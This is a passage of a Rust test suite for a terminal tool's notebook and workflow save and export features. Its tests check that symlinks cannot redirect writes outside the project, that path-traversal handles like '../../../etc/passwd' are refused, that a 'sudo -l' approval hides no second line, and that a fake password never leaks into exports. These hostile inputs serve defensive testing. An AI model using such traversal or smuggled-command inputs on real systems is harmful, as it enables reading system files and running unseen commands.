            std::os::unix::fs::symlink(target, &planted).expect("plant the link");
            let before: Vec<_> = std::fs::read_dir(elsewhere.path())
                .expect("list elsewhere")
                .map(|e| e.expect("an entry").file_name())
                .collect();

            let refused = save_notebook(&store, project.path(), handle, document.clone(), None);

            assert_eq!(
                std::fs::read_to_string(&victim).expect("read the victim back"),
                "export EDITOR=vim\n",
                "{link}: the save wrote outside the project"
            );
            let after: Vec<_> = std::fs::read_dir(elsewhere.path())
                .expect("list elsewhere")
                .map(|e| e.expect("an entry").file_name())
                .collect();
            assert_eq!(before, after, "{link}: the save created something outside");
            let refused =
                refused.expect_err(&format!("{link}: a save through a link was accepted"));
            assert_eq!(refused.code, "notebook_not_written", "{link}: {refused:?}");
            assert!(
                refused.message.contains("Nothing was written"),
                "{link}: {refused:?}"
            );
        }
    }

    #[test]
    fn saving_more_runs_than_a_cell_keeps_writes_the_newest_and_says_how_many_went() {
        // The file is committed, so an unbounded run log turns every rerun into somebody's
        // diff. What is dropped is a reference: the Blocks themselves stay in the history
        // store.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let mut cell = block_engine::notebook::Cell::new("make test");
        for i in 0..(block_engine::notebook::MAX_RUNS_PER_CELL + 2) {
            cell.runs.push(block_engine::notebook::RunRef {
                block_id: format!("blk_{i}"),
                at: None,
                exit_code: Some(0),
                status: Some("succeeded".to_string()),
                command: "make test".to_string(),
                unrecognised: Vec::new(),
            });
        }
        let document = block_engine::Notebook {
            segments: vec![block_engine::notebook::Segment::Cell(cell)],
            problems: Vec::new(),
        };

        let saved = save_notebook(&store, project.path(), "notebooks/loop.md", document, None)
            .expect("save");
        assert_eq!(saved.runs_dropped, 2);
        let NotebookSegmentView::Cell(written) = &saved.segments[0] else {
            panic!("expected a cell");
        };
        assert_eq!(
            written.runs.len(),
            block_engine::notebook::MAX_RUNS_PER_CELL
        );
        assert_eq!(written.runs[0].block_id, "blk_2", "the newest went");
    }

    #[test]
    fn a_notebook_that_could_not_be_read_says_why_rather_than_that_it_does_not_exist() {
        // It is in `.tervin/notebooks/` and the user can see it in the listing. "No such
        // notebook" about a file somebody is looking at is a sentence nobody can act on.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        add_a_notebook(
            &project,
            "enormous.md",
            &"x".repeat(block_engine::workspace_dir::MAX_MEMBER_BYTES as usize + 1),
        );

        let refused = open_notebook(&store, project.path(), "notebooks/enormous.md")
            .expect_err("an oversized notebook was opened");
        assert_eq!(refused.code, "notebook_unreadable");
        assert!(refused.message.contains("enormous.md"), "{refused:?}");
        assert!(
            refused
                .message
                .contains(&block_engine::workspace_dir::MAX_MEMBER_BYTES.to_string()),
            "{refused:?}"
        );
        // And it is in the list as a problem rather than missing from it.
        let list = notebook_list(&store, project.path());
        assert_eq!(list.problems.len(), 1);
        assert_eq!(list.problems[0].path, "notebooks/enormous.md");
    }

    #[test]
    fn a_notebook_no_parser_could_finish_reading_is_still_opened_with_its_prose() {
        // Every markdown file is a document. What could not be read as a cell or a
        // reference travels with it and names its line, rather than making the file
        // unopenable — which is `workspace_dir`'s argument about a broken workflow,
        // applied where the file is prose that happens to contain commands.
        let project = testbed();
        let store = block_engine::Store::open_in_memory().expect("an in-memory store");
        let path = add_a_notebook(
            &project,
            "half.md",
            "# Half\n\n```tervin-run\nblock blk_1\ncommand make test\n```\n",
        );

        let view = open_notebook(&store, project.path(), &path).expect("open");
        assert_eq!(view.title.as_deref(), Some("Half"));
        assert_eq!(view.problems.len(), 1);
        assert_eq!(view.problems[0].line, 3);
        assert!(
            view.problems[0].detail.contains("directly above"),
            "{}",
            view.problems[0].detail
        );
    }

    /// Export, which is spec 06.5's whole answer to Warp Drive's share-as-a-link half.
    ///
    /// Real files on both sides: a real `.tervin/` read by real discovery, and a real
    /// destination on disk read back after the write. What is asserted is the contents
    /// rather than that a call returned — a command that answered with a path and wrote
    /// an empty file would satisfy every assertion about the path.
    mod export {
        use super::*;

        /// A notebook with one cell that has been run, written so the run's Block id can
        /// be substituted after the store has issued it.
        fn ran_notebook(block_id: &str) -> String {
            format!(
                "# Getting a database locally\n\nRun this first.\n\n\
                 ```sh tervin\ndocker compose up -d\n```\n\
                 ```tervin-run\nblock {block_id}\nat 2026-08-12T09:30:00Z\nexit 0\n\
                 status succeeded\ncommand docker compose up -d\n```\n\n\
                 Then load the schema.\n\n```sh tervin\npsql -f db/schema.sql\n```\n"
            )
        }

        /// A destination inside a temporary directory, named but not created.
        fn destination(dir: &tempfile::TempDir, name: &str) -> String {
            scratch(dir).join(name).display().to_string()
        }

        #[test]
        fn an_exported_workflow_is_the_committed_file_byte_for_byte() {
            // The claim that makes this an export rather than a re-serialisation: what
            // lands on disk is the author's YAML, comments, key order and all. A writer
            // here would produce a document Tervin composed out of one somebody else
            // wrote, and the difference would show up in a review of the file.
            let project = testbed();
            let out = tempfile::TempDir::new().expect("a temporary directory");
            let to = destination(&out, "release.yaml");

            let written = export_workflow(project.path(), "workflows/release.yaml", &to)
                .expect("the workflow exported");

            let source =
                std::fs::read_to_string(project.path().join(".tervin/workflows/release.yaml"))
                    .expect("the committed file");
            let landed = std::fs::read_to_string(&written.path).expect("the exported file");
            assert_eq!(landed, source);
            assert_eq!(written.bytes, source.len());
            assert_eq!(written.path, to);
            assert_eq!((written.runs_written, written.runs_unresolved), (0, 0));
        }

        #[test]
        fn a_notebook_exported_without_output_carries_none_of_what_the_run_printed() {
            // The default, and the one that has to be right: `.tervin/` is committed and
            // output routinely carries a token, an internal hostname or a home directory.
            // Asserting the file equals the document is not enough on its own — the
            // secret is asserted absent by name, because that is the failure.
            let project = testbed();
            let store = block_engine::Store::open_in_memory().expect("an in-memory store");
            let block = record_a_block(
                &store,
                "docker compose up -d",
                0,
                "Creating db ... done\nPGPASSWORD=hunter2\n",
            );
            let path = add_a_notebook(&project, "database.md", &ran_notebook(&block));
            let out = tempfile::TempDir::new().expect("a temporary directory");
            let to = destination(&out, "database.md");

            let written = export_notebook(&store, project.path(), &path, &to, false)
                .expect("the notebook exported");

            let landed = std::fs::read_to_string(&written.path).expect("the exported file");
            assert_eq!(landed, ran_notebook(&block), "the document, unaltered");
            assert!(
                !landed.contains("hunter2"),
                "an export with output off wrote what the run printed: {landed}"
            );
            assert_eq!((written.runs_written, written.runs_unresolved), (0, 0));
        }

        #[test]
        fn an_export_with_output_carries_it_and_says_in_the_file_that_tervin_put_it_there() {
            // The one place in the product where command output is written into a
            // document. The disclosure is in the file rather than only in the window that
            // made it, because the file outlives the window and whoever opens it next has
            // no way to know the committed notebook holds none of this.
            let project = testbed();
            let store = block_engine::Store::open_in_memory().expect("an in-memory store");
            // Output that opens a fence of its own: a document written with a three-tick
            // fence around this would read back cut in half.
            let block = record_a_block(
                &store,
                "docker compose up -d",
                0,
                "```\nCreating db ... done\n```\n",
            );
            let path = add_a_notebook(&project, "database.md", &ran_notebook(&block));
            let out = tempfile::TempDir::new().expect("a temporary directory");
            let to = destination(&out, "database.md");

            let written = export_notebook(&store, project.path(), &path, &to, true)
                .expect("the notebook exported");
            let landed = std::fs::read_to_string(&written.path).expect("the exported file");

            // The document first, unaltered, and the added part after it.
            assert!(
                landed.starts_with(&ran_notebook(&block)),
                "the notebook was rewritten rather than appended to: {landed}"
            );
            assert!(landed.contains("## What each run printed"), "{landed}");
            assert!(
                landed.contains("It is not part of the notebook in .tervin/"),
                "the file does not say Tervin put the output there: {landed}"
            );
            assert!(landed.contains("### Cell 1"), "{landed}");
            assert!(landed.contains("Creating db ... done"), "{landed}");
            // Four backticks, because the output holds three. A fence chosen without
            // reading the body would close on the output's own line.
            assert!(
                landed.contains("````text"),
                "the output fence is not wide enough for what it holds: {landed}"
            );
            // The Block's own status and id, not the file's claim about them.
            assert!(landed.contains(&format!("Block {block}")), "{landed}");
            assert!(landed.contains("Succeeded · exit 0"), "{landed}");
            // Cell 2 has never been run, so it has no section here.
            assert!(!landed.contains("### Cell 2"), "{landed}");
            assert_eq!((written.runs_written, written.runs_unresolved), (1, 0));
        }

        #[test]
        fn a_run_this_machine_cannot_resolve_is_named_in_the_export_rather_than_left_out() {
            // A reference with no Block behind it is not a run that printed nothing, and
            // it is not "aged out" either: retention dropping the id and the reference
            // arriving with somebody else's commit are indistinguishable from here. An
            // export that silently omitted it would read as a cell nobody ran.
            let project = testbed();
            let store = block_engine::Store::open_in_memory().expect("an in-memory store");
            let path = add_a_notebook(&project, "database.md", &ran_notebook("blk_gone"));
            let out = tempfile::TempDir::new().expect("a temporary directory");
            let to = destination(&out, "database.md");

            let written = export_notebook(&store, project.path(), &path, &to, true)
                .expect("the notebook exported");
            let landed = std::fs::read_to_string(&written.path).expect("the exported file");

            assert!(
                landed.contains("Recorded here: succeeded · exit 0"),
                "{landed}"
            );
            assert!(
                landed.contains("Block blk_gone is not in this machine's history"),
                "{landed}"
            );
            assert!(
                landed.contains("may have passed the history retention setting"),
                "{landed}"
            );
            assert_eq!((written.runs_written, written.runs_unresolved), (0, 1));
        }

        #[test]
        fn a_destination_that_cannot_be_written_is_refused_with_the_reason_and_leaves_nothing() {
            // Three refusals, each naming what a reader can act on. The last is the one
            // worth driving for real: `fs::write` reports a permission failure and the
            // sentence has to carry both the path and the operating system's own words,
            // because "export failed" leaves somebody looking at a directory they own.
            let project = testbed();
            let out = tempfile::TempDir::new().expect("a temporary directory");

            let a_directory = export_workflow(
                project.path(),
                "workflows/release.yaml",
                &scratch(&out).display().to_string(),
            )
            .expect_err("a directory was written to as a file");
            assert_eq!(a_directory.code, "bad_destination");
            assert!(
                a_directory.message.contains("is a directory"),
                "{a_directory:?}"
            );

            let relative =
                export_workflow(project.path(), "workflows/release.yaml", "release.yaml")
                    .expect_err("a relative destination was accepted");
            assert_eq!(relative.code, "bad_destination");
            assert!(
                relative.message.contains("not an absolute path"),
                "{relative:?}"
            );

            let missing = export_workflow(
                project.path(),
                "workflows/release.yaml",
                &scratch(&out)
                    .join("no/such/directory/release.yaml")
                    .display()
                    .to_string(),
            )
            .expect_err("a path with no parent directory was written");
            assert_eq!(missing.code, "export_not_written");
            assert!(missing.message.contains("release.yaml"), "{missing:?}");

            refused_by_permissions(&project, &out);
        }

        /// The permission case, driven against a real read-only directory.
        ///
        /// Its own function because it has a reason to do nothing: a suite running as
        /// root can write into a mode 0o555 directory, so the refusal under test cannot
        /// happen there. That is probed rather than assumed — a `geteuid` check would
        /// need a dependency, and the probe answers the question that actually matters.
        #[cfg(unix)]
        fn refused_by_permissions(project: &tempfile::TempDir, out: &tempfile::TempDir) {
            use std::os::unix::fs::PermissionsExt;

            let locked = scratch(out).join("locked");
            std::fs::create_dir_all(&locked).expect("the directory");
            std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o555))
                .expect("make it read-only");

            let probe = locked.join("probe");
            let enforced = std::fs::write(&probe, b"").is_err();
            let outcome = export_workflow(
                project.path(),
                "workflows/release.yaml",
                &locked.join("release.yaml").display().to_string(),
            );

            // Put back before asserting, so a failure here does not also fail the
            // temporary directory's own cleanup.
            std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755))
                .expect("put the permissions back");
            if !enforced {
                let _ = std::fs::remove_file(&probe);
                return;
            }

            let refused = outcome.expect_err("a read-only directory was written into");
            assert_eq!(refused.code, "export_not_written");
            assert!(
                refused.message.contains("release.yaml"),
                "the refusal does not name the file: {refused:?}"
            );
            assert!(
                refused.message.contains("denied") || refused.message.contains("Permission"),
                "the refusal does not carry the system's own reason: {refused:?}"
            );
            assert!(
                !locked.join("release.yaml").exists(),
                "the refusal left a file behind"
            );
        }

        #[cfg(not(unix))]
        fn refused_by_permissions(_project: &tempfile::TempDir, _out: &tempfile::TempDir) {}

        #[test]
        fn an_export_names_a_document_the_project_committed_and_nothing_else() {
            // The other half of the bound on an unconfined destination: the *contents*
            // are never the caller's. A handle that names no document in `.tervin/` is
            // refused before anything is written, so this route cannot be used to copy an
            // arbitrary file to an arbitrary place.
            let project = testbed();
            let store = block_engine::Store::open_in_memory().expect("an in-memory store");
            let out = tempfile::TempDir::new().expect("a temporary directory");
            let to = destination(&out, "stolen");

            for handle in [
                "../../../etc/passwd",
                "workflows/nope.yaml",
                "commands.toml",
            ] {
                let refused = export_workflow(project.path(), handle, &to)
                    .expect_err("{handle} was exported as a workflow");
                assert_eq!(refused.code, "no_such_workflow", "{handle}: {refused:?}");
            }
            for handle in ["../../../etc/passwd", "notebooks/nope.md"] {
                let refused = export_notebook(&store, project.path(), handle, &to, true)
                    .expect_err("{handle} was exported as a notebook");
                assert_eq!(refused.code, "no_such_notebook", "{handle}: {refused:?}");
            }
            assert!(
                !PathBuf::from(&to).exists(),
                "a refused export wrote a file anyway"
            );
        }
    }

    /// #260's input: the banner and the menu read `sudo -l` and nothing said a second line
    /// existed.
    #[test]
    fn an_approval_label_marks_an_action_it_does_not_show_whole() {
        assert_eq!(
            approval_label("sudo -l\nprintf '%s\\n' second"),
            "sudo -l (+1 more line)"
        );
        assert_eq!(approval_label("a\nb\nc"), "a (+2 more lines)");
        assert_eq!(approval_label("sudo -l\n"), "sudo -l (continues)");
        assert_eq!(approval_label("sudo -l"), "sudo -l");
    }
}

#[cfg(test)]
mod off_the_loop_tests {
    use std::sync::{Arc, Mutex};

    #[derive(Clone, Default)]
    struct Log(Arc<Mutex<Vec<u8>>>);

    impl std::io::Write for Log {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            self.0.lock().unwrap().extend_from_slice(bytes);
            Ok(bytes.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    #[test]
    fn a_job_that_panics_off_the_event_loop_is_named_in_the_log() {
        let log = Log::default();
        let writer = log.clone();
        let subscriber = tracing_subscriber::fmt()
            .with_writer(move || writer.clone())
            .with_ansi(false)
            .finish();
        tracing::subscriber::with_default(subscriber, || {
            tokio::runtime::Builder::new_current_thread()
                .build()
                .unwrap()
                .block_on(super::off_the_loop("recording a Thread's state", || {
                    panic!("the database went away")
                }));
        });
        let said = String::from_utf8(log.0.lock().unwrap().clone()).unwrap();
        assert!(said.contains("recording a Thread's state failed"), "{said}");
    }
}
